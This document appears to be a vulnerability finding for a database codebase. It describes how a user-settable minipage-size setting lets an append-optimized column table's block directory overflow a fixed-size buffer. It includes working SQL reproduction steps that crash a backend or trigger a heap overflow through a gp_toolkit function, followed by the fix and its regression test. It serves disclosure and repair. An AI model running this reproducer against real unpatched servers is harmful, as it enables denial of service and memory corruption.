# AO block-directory minipage bounds

## Finding

`gp_blockdirectory_minipage_size` is registered as `PGC_USERSET` in
`src/backend/utils/misc/guc_gp.c`. An AO column-table owner can set it to `1`.
`IsMinipageFull()` in `src/include/cdb/cdbappendonlyblockdirectory.h` used to
compare the buffered entry count with that setting using equality. If a
minipage already contained more entries than the new setting, the flush was
skipped. `insert_new_entry()` in
`src/backend/access/appendonly/appendonlyblockdirectory.c` then wrote at
`entry[numMinipageEntries]`; its only pre-write bound was an `Assert`.

The count can exceed the physical capacity (161 entries in the tested build)
and be persisted. The public `gp_toolkit.__gp_aoblkdir(regclass)` UDF then
passes that oversized minipage to `copy_out_minipage()`, which previously
copied the full varlena value into a buffer sized for 161 entries.

## Reachability

An authenticated table owner can create an AO column table and index, insert
rows, set this `PGC_USERSET` GUC, insert again, and call the gp_toolkit UDF.
The path has no superuser requirement. The gp_toolkit schema grants usage to
PUBLIC; `__gp_aoblkdir` has default function EXECUTE privileges.

## Reproduction

Run the following as the table owner on a vulnerable cassert build:

```sql
CREATE TABLE ao_minipage_probe(i int)
  WITH (appendoptimized=true, orientation=column);
CREATE INDEX ao_minipage_probe_i ON ao_minipage_probe(i);
INSERT INTO ao_minipage_probe SELECT generate_series(1, 60000);
SET gp_blockdirectory_minipage_size = 1;
INSERT INTO ao_minipage_probe VALUES (60001);
```

The last statement terminates the backend with `FATAL XX000` at
`appendonlyblockdirectory.c:1303`: `minipageInfo->numMinipageEntries <
(uint32) gp_blockdirectory_minipage_size` is false because the saved minipage
has more than one entry. This short case demonstrates the violated invariant
in a cassert build; by itself, it does not reach the physical array bound in
an assertion-free release build.

On an assertion-free vulnerable build, use psql to run the setup above with
two initial inserts (`1..10000` and `10001..20000`) and then generate 79 more
separate INSERT statements:

```sql
SELECT format(
  'INSERT INTO ao_minipage_probe SELECT generate_series(%s, %s)',
  20000 + g * 10000 + 1,
  20000 + (g + 1) * 10000)
FROM generate_series(1, 79) AS g
\gexec
SELECT count(*) FROM gp_toolkit.__gp_aoblkdir('ao_minipage_probe'::regclass);
```

Each generated statement is sent separately by `\gexec`. The checked-in
[reproducer](aoblkdir-minipage-repro.sql) is the same SQL sequence. The
persisted minipage reaches `nEntry=162` (capacity 161); ASAN reports a
heap-buffer overflow in `copy_out_minipage()` at
`src/include/cdb/cdbappendonlyblockdirectory.h:360` when the UDF copies it.
The self-contained ASAN report and stack are in
[aoblkdir-minipage-asan.txt](aoblkdir-minipage-asan.txt).

## Fix and regression coverage

Treat an entry count greater than or equal to the configured minipage limit as
full. Validate persisted minipage size and entry count before copying it into
the fixed-size buffer, so metadata created by an older vulnerable build
returns a data-corruption error rather than writing past the buffer. The
`uaocs_catalog_tables` regression uses a bounded 160-statement sequence
after lowering the limit, then calls `__gp_aoblkdir`; this allows one or more
entries per segment per statement in a multi-segment test cluster. The pre-fix
cassert build fails on the first generated INSERT, while an assertion-free
ASAN build reaches the physical-bound case.
